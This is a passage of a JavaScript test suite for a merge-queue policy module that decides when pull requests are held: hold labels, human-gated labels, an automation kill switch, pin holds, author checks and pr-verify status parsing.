    assert.equal(holdsModule.humanGatedLabel({ config: { role_labels: { "human-gated": `${pad}hitl${pad}` } } }), "hitl", JSON.stringify(pad));
  }
});

test("queueHolds: a human-gated setting that is no label holds every pull request and names the setting", () => {
  const role = (label) => ({ config: { role_labels: { "human-gated": label } } });
  const label = "tracker.config.role_labels.human-gated is not a label";
  for (const [tracker, why] of [
    ...["", " ", "a,b", 'a"b', "a\tb", "a\n", ".", " .. ", 7, true, false, ["a"], [], { name: "a" }].map((value) => [role(value), label]),
    ...[["human-gated"], "x", false].map((value) => [{ config: { role_labels: value } }, "tracker.config.role_labels is not a mapping"]),
    ...[[], "x"].map((value) => [{ config: value }, "tracker.config is not a mapping"]),
    ...[[], "x"].map((value) => [value, "tracker is not a mapping"]),
  ]) {
    const held = `#7 is held: docs/conventions/work-items.yaml: ${why}. Correct it on the base branch with a merge outside the queue, then re-queue to merge.`;
    assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull({ labels: [] }), tracker }), [held], JSON.stringify(tracker));
    const both = holdsModule.queueHolds({ pull: queuedPull({ labels: [{ name: "do-not-merge" }] }), tracker });
    assert.deepEqual([both.length, both[0]], [2, held], JSON.stringify(tracker));
  }
});

test("trackerBindingText: a .yaml file's tracker mapping as JSON, null when it binds none; any other file as is", () => {
  const dir = tempDir("tracker-binding-");
  const yaml = join(dir, "work-items.yaml");
  writeFileSync(yaml, 'ai_disclaimer: false\ntracker:\n  schema_version: "1.0"\n  provider: "github"\n  config:\n    lease_ttl_hours: 24\n    role_labels:\n      human-gated: "hitl"\n');
  const bound = JSON.parse(holdsModule.trackerBindingText(yaml));
  assert.deepEqual(bound, { schema_version: "1.0", provider: "github", config: { lease_ttl_hours: 24, role_labels: { "human-gated": "hitl" } } });
  assert.equal(holdsModule.humanGatedLabel(bound), "hitl");
  writeFileSync(yaml, "ai_disclaimer: false\n");
  assert.equal(JSON.parse(holdsModule.trackerBindingText(yaml)), null);
  writeFileSync(yaml, "tracker: [unclosed\n");
  assert.throws(() => holdsModule.trackerBindingText(yaml));
  const json = join(dir, ".work-item-tracker.json");
  writeFileSync(json, '{"provider":"github"}');
  assert.equal(holdsModule.trackerBindingText(json), '{"provider":"github"}');
  assert.throws(() => holdsModule.trackerBindingText(join(dir, "absent.yaml")), { code: "ENOENT" });
  assert.equal(holdsModule.TRACKER_BINDING_PATH, "docs/conventions/work-items.yaml");
  const path = process.env.PATH;
  process.env.PATH = dir;
  try {
    const missing = (() => {
      try {
        holdsModule.trackerBindingText(yaml);
      } catch (error) {
        return error;
      }
      return null;
    })();
    assert.ok(missing instanceof Error && missing.code !== "ENOENT", "a missing yq must not read as an absent binding file");
  } finally {
    process.env.PATH = path;
  }
});

test("queueHolds: the kill switch holds only the lanes App's pull request, until both read true", () => {
  const app = { user: { id: 99, type: "Bot" } };
  const text =
    "#7: the lanes kill switch is on (AUTOMATION_LANES_ENABLED or AUTOMATION_LANES_REPO_ENABLED is not 'true'), so no lanes App pull request merges; it merges once both read 'true' and ci-status is re-run, which the lost-runs reconciler does when this is the run's only failure.";
  for (const [name, lanes] of [
    ["off", { ...ON, enabled: "false" }],
    ["repo off", { ...ON, repoEnabled: "1" }],
    ["unset", { appId: "99" }],
  ]) {
    assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull(app), lanes }), [text], name);
  }
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull(app), lanes: ON }), []);
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull(), lanes: { appId: "99", enabled: "false" } }), [], "a person's");
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull({ user: { id: 99, type: "User" } }), lanes: { appId: "99" } }), [], "a User with the id");
  assert.deepEqual(holdsModule.queueHolds({ pull: queuedPull(app), lanes: { appId: "", enabled: "false" } }), [], "no app id");
});

const QUEUED_PIN = JSON.parse(readFileSync(new URL("./fixtures/queued-pin-hold.json", import.meta.url), "utf8"));
const editAnswer = (calls, answer = QUEUED_PIN.person.edited) => async (method, path, body) => {
  calls.push([method, path, body.query, body.variables.id]);
  if (answer instanceof Error) throw answer;
  return answer;
};
const PINNED_TEXT = "the head the lanes App pinned when it armed auto-merge, so the arm's checks never judged this head";

test("queuedPinHold: the lanes App's pull request queued past its pin holds with ci-status's #19830 text", async () => {
  const { pull, comments } = QUEUED_PIN.lanes;
  const calls = [];
  const held = await holdsModule.queuedPinHold({ pull, comments: comments.slice(0, 1), reviews: [], pinHolds: true, appId: String(QUEUED_PIN.appId) }, editAnswer(calls));
  assert.ok(held?.startsWith(`#19830: its head is not c3db96d8be179bed4d690f5fac1de8951755f650, ${PINNED_TEXT}; `), held);
  assert.deepEqual(calls, [["POST", "/graphql", COMMENT_EDITED_QUERY, "IC_kwDOTCGFQM8AAAABr9LvWQ"]]);
  assert.equal(
    await holdsModule.queuedPinHold({ pull, comments, reviews: [], pinHolds: true, appId: String(QUEUED_PIN.appId) }, editAnswer([])),
    null,
    "the pin it merged under names its head",
  );
});

test("queuedPinHold: a person's pull request the lanes App pinned at another head holds with ci-status's #19855 text", async () => {
  const { pull, comments, reviews } = QUEUED_PIN.person;
  const held = await holdsModule.queuedPinHold({ pull, comments, reviews, pinHolds: true, appId: String(QUEUED_PIN.appId) }, editAnswer([]));
  assert.ok(held?.startsWith(`#19855: its head is not e83b6b7873b64072614f5c8d2bdc03f96ef33bd6, ${PINNED_TEXT}; `), held);
  assert.ok(held.endsWith("."), held);
});

test("queuedPinHold: an unread pin edit time leaves the pin to ci-status", async () => {
  const { pull, comments, reviews } = QUEUED_PIN.person;
  const appId = String(QUEUED_PIN.appId);
  assert.equal(await holdsModule.queuedPinHold({ pull, comments, reviews, appId }, editAnswer([], new Error("HTTP 502"))), null, "a failed read");
  assert.equal(await holdsModule.queuedPinHold({ pull, comments, reviews, appId }, editAnswer([], { data: { node: null } })), null, "no node");
});

test("queuedPinHold: any person's approval of the queued head leaves the pin to ci-status's trusted-actor lift", async () => {
  const { comments, reviews } = QUEUED_PIN.person;
  const { approval } = QUEUED_PIN;
  const pull = { ...QUEUED_PIN.person.pull, head: { sha: approval.commit_id } };
  const appId = String(QUEUED_PIN.appId);
  assert.ok((await holdsModule.queuedPinHold({ pull, comments, reviews, appId, pinHolds: true }, editAnswer([])))?.startsWith("#19855: its head is not e83b6b78"), "unapproved, it holds");
  assert.equal(await holdsModule.queuedPinHold({ pull, comments, reviews: [...reviews, approval], appId, pinHolds: true }, editAnswer([])), null);
});

test("queuedPinHold: with merge.pin-hold off, a pin that would hold answers null and leaves a note", async () => {
  const { pull, comments, reviews } = QUEUED_PIN.person;
  const appId = String(QUEUED_PIN.appId);
  for (const pinHolds of [undefined, false, "false", ""]) {
    const notes = [];
    assert.equal(await holdsModule.queuedPinHold({ pull, comments, reviews, appId, pinHolds, notes }, editAnswer([])), null, String(pinHolds));
    assert.equal(notes.length, 1, String(pinHolds));
    assert.ok(notes[0].startsWith("#19855: pin holds are off (merge.pin-hold), so nothing holds it for this: its head is not e83b6b78"), notes[0]);
  }
  const notes = [];
  assert.equal(await holdsModule.queuedPinHold({ pull, comments: [], reviews, appId, notes }, editAnswer([])), null);
  assert.deepEqual(notes, [], "no pin, no note");
});

test("queuedPinHold: no reads, no lanes App id, or no pin answer null and read nothing", async () => {
  const { pull, comments, reviews } = QUEUED_PIN.person;
  const appId = String(QUEUED_PIN.appId);
  const calls = [];
  for (const [name, input] of [
    ["no comments", { pull, reviews, appId }],
    ["no reviews", { pull, comments, appId }],
    ["no app id", { pull, comments, reviews, appId: "" }],
    ["no pin", { pull, comments: [], reviews, appId }],
  ]) {
    assert.equal(await holdsModule.queuedPinHold(input, editAnswer(calls)), null, name);
  }
  assert.deepEqual(calls, []);
});

test("queueHolds: a pull request or label list that does not read throws", () => {
  assert.throws(() => holdsModule.queueHolds({ pull: { number: 7, head: {} } }), /does not read/);
  assert.throws(() => holdsModule.queueHolds({ pull: queuedPull({ labels: null }) }), /labels are not a list/);
});

test("authorSkip judges an author as resolve-pr.mjs and ci-status's queue author checks did", () => {
  const OWNERS = [153232337, 337859524];
  const LANE_ID = "melodic-automation-lanes[bot]";
  const LANE = { id: 337595936, login: LANE_ID, type: "Bot" };
  const LANE_SPELLED = { id: 337595936, login: "Melodic-Automation-Lanes", type: "Bot" };
  const LANE_NAMED_USER = { id: 1, login: "melodic-automation-lanes", type: "User" };
  const OWNER = { id: 153232337, login: "kyle-sexton", type: "User" };
  const OWNER_LOGIN_OTHER_ID = { id: 153232338, login: "kyle-sexton", type: "User" };
  const LISTED_BOT = { id: 337859524, login: "melodic-release[bot]", type: "Bot" };
  const LISTED_ORG = { id: 153232337, login: "kyle-sexton", type: "Organization" };
  const HUMAN = { id: 2, login: "someone", type: "User" };
  const DEPENDABOT = { id: 49699333, login: "dependabot[bot]", type: "Bot" };
  const RENOVATE_APP = { id: 3, login: "app/renovate", type: "Bot" };
  const DEPENDABOT_USER = { id: 5, login: "dependabot", type: "User" };
  const LISTED_DEPENDABOT = { id: 153232337, login: "dependabot[bot]", type: "Bot" };
  const NO_LOGIN_BOT = { id: 6, login: null, type: "Bot" };
  const rows = [
    [LANE, "lane", LANE_ID, null],
    [LANE, "lane-or-owner", LANE_ID, null],
    [LANE, "any", LANE_ID, null],
    [LANE_SPELLED, "lane", LANE_ID, null],
    [LANE_SPELLED, "lane-or-owner", LANE_ID, null],
    [LANE_NAMED_USER, "lane", LANE_ID, "author-not-lane"],
    [LANE_NAMED_USER, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [LANE_NAMED_USER, "any", LANE_ID, null],
    [OWNER, "lane", LANE_ID, "author-not-lane"],
    [OWNER, "lane-or-owner", LANE_ID, null],
    [OWNER, "any", LANE_ID, null],
    [OWNER_LOGIN_OTHER_ID, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [LISTED_BOT, "lane", LANE_ID, "author-not-lane"],
    [LISTED_BOT, "lane-or-owner", LANE_ID, null],
    [LISTED_ORG, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [LISTED_ORG, "any", LANE_ID, null],
    [HUMAN, "lane", LANE_ID, "author-not-lane"],
    [HUMAN, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [HUMAN, "any", LANE_ID, null],
    [DEPENDABOT, "any", LANE_ID, "dependency-manager"],
    [RENOVATE_APP, "lane-or-owner", LANE_ID, "dependency-manager"],
    [DEPENDABOT_USER, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [DEPENDABOT_USER, "any", LANE_ID, null],
    [LISTED_DEPENDABOT, "lane-or-owner", LANE_ID, "dependency-manager"],
    [NO_LOGIN_BOT, "lane-or-owner", LANE_ID, "author-not-lane-or-owner"],
    [NO_LOGIN_BOT, "any", LANE_ID, null],
    [LANE, "everyone", LANE_ID, "verify-authors-invalid"],
    [OWNER, "everyone", LANE_ID, "verify-authors-invalid"],
    [LANE, "- lane", LANE_ID, "verify-authors-invalid"],
    [OWNER, "", LANE_ID, "verify-authors-invalid"],
    [LANE, "Lane", LANE_ID, "verify-authors-invalid"],
    [LANE, "lane", "", "author-not-lane"],
    [LANE, "lane", " Melodic-Automation-Lanes ", null],
    [LANE, "lane", "melodic-release[bot]", "author-not-lane"],
    [NO_LOGIN_BOT, "lane", "", "author-not-lane"],
    [LISTED_BOT, "lane", "melodic-release[bot]", null],
  ];
  for (const [user, mode, identity, want] of rows) {
    assert.equal(holdsModule.authorSkip(user, mode, identity, OWNERS), want, JSON.stringify({ user, mode, identity }));
  }
  assert.equal(holdsModule.authorSkip(OWNER, "lane-or-owner", LANE_ID, []), "author-not-lane-or-owner", "an empty list");
});

test("judgedAuthorHolds holds another judged author's pull request on a FAIL, the repeated-fail cap included", () => {
  for (const [refusal, want] of [
    ["verify:fail", true],
    ["verify:earlier-fail", true],
    ["verify:repeated-fail", true],
    ["verify:missing", false],
    ["verify:spec-changed", false],
    ["verify:unreadable", false],
    [null, false],
    ["", false],
    ["VERIFY:FAIL", false],
  ]) {
    assert.equal(holdsModule.judgedAuthorHolds(refusal), want, String(refusal));
  }
});

test("the lifters entry prints pathLifters over a reviews file and the trusted-actor list, and exits non-zero on an unreadable input", () => {
  const dir = tempDir("merge-holds-lifters-");
  const file = (name, text) => (writeFileSync(join(dir, name), text), join(dir, name));
  const row = (id, login, state, commit = HEAD, at = "2026-10-23T11:00:00Z") => JSON.stringify({ user: { id, login, type: "User" }, state, commit_id: commit, submitted_at: at });
  const actors = file("actors", JSON.stringify({ actors: [{ kind: "human", login: "owner-person", id: 5 }, { kind: "human", login: "a-person", id: 6 }, { kind: "human", login: "late-person", id: 7 }] }));
  const reviews = file(
    "reviews",
    [row(5, "owner-person", "APPROVED"), row(6, "a-person", "APPROVED"), row(7, "late-person", "APPROVED"), row(7, "late-person", "CHANGES_REQUESTED", HEAD, "2026-10-23T12:00:00Z"), row(8, "stranger", "APPROVED"), row(5, "owner-person", "APPROVED", OLD), ""].join("\n"),
  );
  const cli = (...args) => spawnSync(process.execPath, [new URL("./merge-holds.mjs", import.meta.url).pathname, "lifters", ...args], { encoding: "utf8" });
  const lifted = cli(reviews, actors, HEAD);
  assert.equal(lifted.status, 0, lifted.stderr);
  assert.equal(lifted.stdout, "a-person, owner-person\n");
  const none = cli(file("none", ""), actors, HEAD);
  assert.deepEqual([none.status, none.stdout], [0, "\n"], "no lifter prints an empty line");
  for (const [label, args] of [
    ["a missing reviews file", [join(dir, "missing"), actors, HEAD]],
    ["a reviews line that is not JSON", [file("broken", "{"), actors, HEAD]],
    ["a missing trusted-actor list", [reviews, join(dir, "missing"), HEAD]],
    ["a trusted-actor list with no actors", [reviews, file("empty", "{}"), HEAD]],
    ["a head that is not a SHA", [reviews, actors, "main"]],
    ["no arguments", []],
  ]) {
    const run = cli(...args);
    assert.notEqual(run.status, 0, label);
    assert.equal(run.stdout, "", label);
  }
});

const STATUS_API = JSON.parse(readFileSync(new URL("./fixtures/status-api.json", import.meta.url), "utf8"));
const [STATUS_ENTRY] = STATUS_API.combined_status.statuses;
const headStatus = (...entries) => {
  const statuses = [...entries.map(([state, description]) => ({ ...STATUS_ENTRY, context: "pr-verify", state, description })), STATUS_ENTRY];
  return { ...STATUS_API.combined_status, statuses, total_count: statuses.length };
};

test("verifyState reads the head's pr-verify state for the pull request its description names, and none for another's", () => {
  assert.equal(holdsModule.verifyState(headStatus(["success", "#41: pr-verify PASS on this head"]), 41), "success");
  assert.equal(holdsModule.verifyState(headStatus(["failure", "#41: pr-verify FAIL on this head"]), "41"), "failure");
  for (const [label, combined] of [
    ["another pull request's pass at the same commit", headStatus(["success", "#7: pr-verify PASS on this head"])],
    ["a number that only starts with this one", headStatus(["success", "#410: pr-verify PASS on this head"])],
    ["a success no verdict wrote", headStatus(["success", "author not judged (merge.verify-authors: lane)"])],
    ["no pr-verify status", headStatus()],
  ]) {
    assert.equal(holdsModule.verifyState(combined, 41), "", label);
  }
  for (const [label, combined] of [
    ["a list cut short", { ...headStatus(), total_count: 2 }],
    ["a count that is not a number", { ...headStatus(), total_count: "1" }],
    ["no list", { total_count: 0 }],
  ]) {
    assert.throws(() => holdsModule.verifyState(combined, 41), /did not come back whole/, label);
  }
});

test("verifyHold is null on this pull request's success and its hold line otherwise", () => {
  assert.equal(holdsModule.verifyHold(headStatus(["success", "#41: pr-verify FAIL lifted: a-person approved this head"]), 41, HEAD), null);
  assert.equal(holdsModule.verifyHold(headStatus(["success", "#7: pr-verify PASS on this head"]), 41, HEAD), holdsModule.verifyMissingLine(41, HEAD));
  for (const state of holdsModule.VERIFY_STATES) {
    assert.equal(holdsModule.verifyHold(headStatus([state, "#41: pr-verify FAIL on this head"]), 41, HEAD), holdsModule.verifyNotPassedLine(41, HEAD, state));
  }
});

test("the verify-state entry prints verifyState over the combined status file it is given, and exits non-zero on a bad input", () => {
  const dir = tempDir("verify-state-");
  const cli = (number, input) => {
    const file = join(dir, "status.json");
    writeFileSync(file, input);
    return spawnSync(process.execPath, [new URL("./merge-holds.mjs", import.meta.url).pathname, "verify-state", ...(number === undefined ? [] : [number, file])], { input: "", encoding: "utf8" });
  };
  const passed = cli("41", JSON.stringify(headStatus(["success", "#41: pr-verify PASS on this head"])));
  assert.deepEqual([passed.status, passed.stdout], [0, "success\n"], passed.stderr);
  assert.deepEqual([cli("41", JSON.stringify(headStatus())).status, cli("41", JSON.stringify(headStatus())).stdout], [0, "\n"], "none prints an empty line");
  for (const [label, number, input] of [
    ["a list cut short", "41", JSON.stringify({ ...headStatus(), total_count: 9 })],
    ["input that is not JSON", "41", "{"],
    ["a number that is not a pull request number", "041", JSON.stringify(headStatus())],
    ["no number", undefined, JSON.stringify(headStatus())],
  ]) {
    const run = cli(number, input);
    assert.notEqual(run.status, 0, label);
    assert.equal(run.stdout, "", label);
  }
  const missing = spawnSync(process.execPath, [new URL("./merge-holds.mjs", import.meta.url).pathname, "verify-state", "41"], { input: JSON.stringify(headStatus()), encoding: "utf8" });
  assert.notEqual(missing.status, 0, "no status file, even with the status on stdin");
});

test("verify-state reads its status file while stdin is a non-blocking pipe whose writer has not written yet", async () => {
  const dir = tempDir("verify-state-race-");
  const file = join(dir, "status.json");
  writeFileSync(file, JSON.stringify(headStatus(["success", "#41: pr-verify PASS on this head"])));
  const run = await runWithLateNonBlockingStdin(new URL("./merge-holds.mjs", import.meta.url).pathname, ["verify-state", "41", file], dir);
  assert.deepEqual([run.status, run.stdout], [0, "success\n"], run.stderr);
});

test("labelHolds holds a hold label whatever its case, as the arm and the guard do", () => {
  const tracker = { config: { role_labels: { "human-gated": "needs-human" } } };
  const caps = (name) => name.replace(/(^|[ -])[a-z]/g, (letter) => letter.toUpperCase());
  for (const name of [...holdsModule.MERGE_HOLD_LABELS, "needs-human"]) {
    for (const label of [name.toUpperCase(), caps(name), { name: caps(name) }]) {
      const reasons = holdsModule.labelHolds([label], tracker, 7);
      assert.equal(reasons.length, 1, `${JSON.stringify(label)} holds`);
      assert.ok(reasons[0].startsWith(`#7 carries `) && reasons[0].includes(`'${name}'`), reasons[0]);
    }
  }
  assert.deepEqual(holdsModule.labelHolds(["Do-Not-Merge-Later", { name: null }, {}], tracker, 7), []);
  assert.deepEqual(holdsModule.heldLabels([{ name: "PR-Verify-Failed" }, "DO-NOT-MERGE"], holdsModule.MERGE_HOLD_LABELS), ["do-not-merge", "pr-verify-failed"]);
});

test("labelHolds adds the tracker binding's merge_hold_labels to the built-in three, which no binding removes", () => {
  const tracker = { config: { merge_hold_labels: ["  On Hold ", "do-not-merge"] } };
  assert.deepEqual(holdsModule.mergeHoldLabels(tracker), [...holdsModule.MERGE_HOLD_LABELS, "On Hold"]);
  assert.deepEqual(holdsModule.mergeHoldLabels({ config: { merge_hold_labels: [] } }), [...holdsModule.MERGE_HOLD_LABELS]);
  for (const unset of [null, {}, { config: null }, { config: { merge_hold_labels: null } }]) {
    assert.deepEqual(holdsModule.mergeHoldLabels(unset), [...holdsModule.MERGE_HOLD_LABELS], JSON.stringify(unset));
  }
  assert.deepEqual(holdsModule.labelHolds([{ name: "on hold" }], tracker, 7), [
    "#7 carries 'On Hold', a hold label of the tracker binding (config.merge_hold_labels); the merge queue removes it. Remove the label and re-queue to merge.",
  ]);
  assert.equal(holdsModule.labelHolds([{ name: "do-not-merge" }], { config: { merge_hold_labels: ["other"] } }, 7).length, 1, "a binding that lists other labels still holds do-not-merge");
  assert.deepEqual(holdsModule.labelHolds([{ name: "on hold" }], null, 7), [], "no binding, no extra label");
  for (const pad of [0xfeff, 0xa0, 0x2028, 0x2029, 0x3000].map((code) => String.fromCodePoint(code))) {
    assert.equal(holdsModule.labelHolds(["on hold"], { config: { merge_hold_labels: [`${pad}on hold${pad}`] } }, 7).length, 1, JSON.stringify(pad));
  }
});

test("labelHolds: a merge_hold_labels that is no list of labels holds every pull request, names the setting once and keeps the other holds", () => {
  const list = "tracker.config.merge_hold_labels is not a list of labels";
  const cases = [
    ...["on hold", "", 7, false, {}, { 0: "on hold" }, ["on hold", ""], [" "], [7], [null], ["~"], [" NULL "], ["\uFEFF"], ["a\tb"], ["on hold\n"], [["a"]]].map((value) => [{ config: { merge_hold_labels: value } }, list]),
    ...["x", ["x"]].map((value) => [{ config: value }, "tracker.config is not a mapping"]),
    ...["x", ["x"]].map((value) => [value, "tracker is not a mapping"]),
  ];
  for (const [tracker, why] of cases) {
    const reason = `#7 is held: docs/conventions/work-items.yaml: ${why}. Correct it on the base branch with a merge outside the queue, then re-queue to merge.`;
    assert.throws(() => holdsModule.mergeHoldLabels(tracker), { message: `docs/conventions/work-items.yaml: ${why}` }, JSON.stringify(tracker));
    assert.deepEqual(holdsModule.labelHolds([], tracker, 7), [reason], JSON.stringify(tracker));
    const held = holdsModule.labelHolds(["needs-human", "Do-Not-Merge"], tracker, 7);
    assert.equal(held[0], reason);
    assert.equal(held.length, why === list ? 3 : 2, "a readable human-gated label still holds beside the built-in ones");
  }
});

test("this repository's tracker binding lists declared live merge hold labels and enforces all built-in holds", () => {
  const binding = JSON.parse(holdsModule.trackerBindingText(repoPath("docs/conventions/work-items.yaml")));
  assert.deepEqual(binding.config.merge_hold_labels, ["do-not-merge", "security: outside-actor"]);
  assert.deepEqual(holdsModule.mergeHoldLabels(binding), [...holdsModule.MERGE_HOLD_LABELS]);
});

test("eval CLI evaluates policy ops in one-shot and --stream modes and fails closed on unknown ops", () => {
  const head = "a".repeat(40);
  const modulePath = repoPath(".github/scripts/pr-merge/merge-holds.mjs");
  const namesTrue = spawnSync(process.execPath, [modulePath, "eval", "names-pull"], {
    input: JSON.stringify({ text: "see #7", number: 7 }),
    encoding: "utf8",
  });
  assert.equal(namesTrue.status, 0, namesTrue.stderr);
  assert.equal(JSON.parse(namesTrue.stdout), true);
  const namesFalse = spawnSync(process.execPath, [modulePath, "eval", "names-pull"], {
    input: JSON.stringify({ text: "see #70", number: 7 }),
    encoding: "utf8",
  });
  assert.equal(namesFalse.status, 0, namesFalse.stderr);
  assert.equal(JSON.parse(namesFalse.stdout), false);
  const badOneShot = spawnSync(process.execPath, [modulePath, "eval", "no-such-op"], {
    input: "{}",
    encoding: "utf8",
  });
  assert.notEqual(badOneShot.status, 0);
  assert.match(badOneShot.stderr, /unknown eval operation/);

  const single = spawnSync(process.execPath, [modulePath, "eval", "path-lifters"], {
    input: JSON.stringify({
      reviews: [{ user: { id: 1, login: "u1", type: "User" }, state: "APPROVED", commit_id: head, submitted_at: "2026-10-26T16:41:00Z" }],
      humans: [1],
      head,
    }),
    encoding: "utf8",
  });
  assert.equal(single.status, 0, single.stderr);
  assert.deepEqual(JSON.parse(single.stdout), ["u1"]);

  const stream = spawnSync(process.execPath, [modulePath, "eval", "--stream"], {
    input: `${JSON.stringify({ op: "refs-numbers", args: { body: "Refs: #42\n" } })}\n${JSON.stringify({ op: "bad-op", args: {} })}\n`,
    encoding: "utf8",
  });
  assert.equal(stream.status, 0, stream.stderr);
  const [first, second] = stream.stdout.trim().split("\n").map((line) => JSON.parse(line));
  assert.deepEqual(first, { ok: true, result: [42] });
  assert.equal(second.ok, false);
  assert.match(second.error, /unknown eval operation/);

  const unknown = spawnSync(process.execPath, [modulePath, "eval", "unknown-op"], { input: "{}", encoding: "utf8" });
  assert.equal(unknown.status, 2);

  const lanes = spawnSync(process.execPath, [modulePath, "eval", "review-lanes"], { input: "{}", encoding: "utf8" });
  assert.equal(lanes.status, 0, lanes.stderr);
  assert.deepEqual(JSON.parse(lanes.stdout), holdsModule.REVIEW_LANES);
});
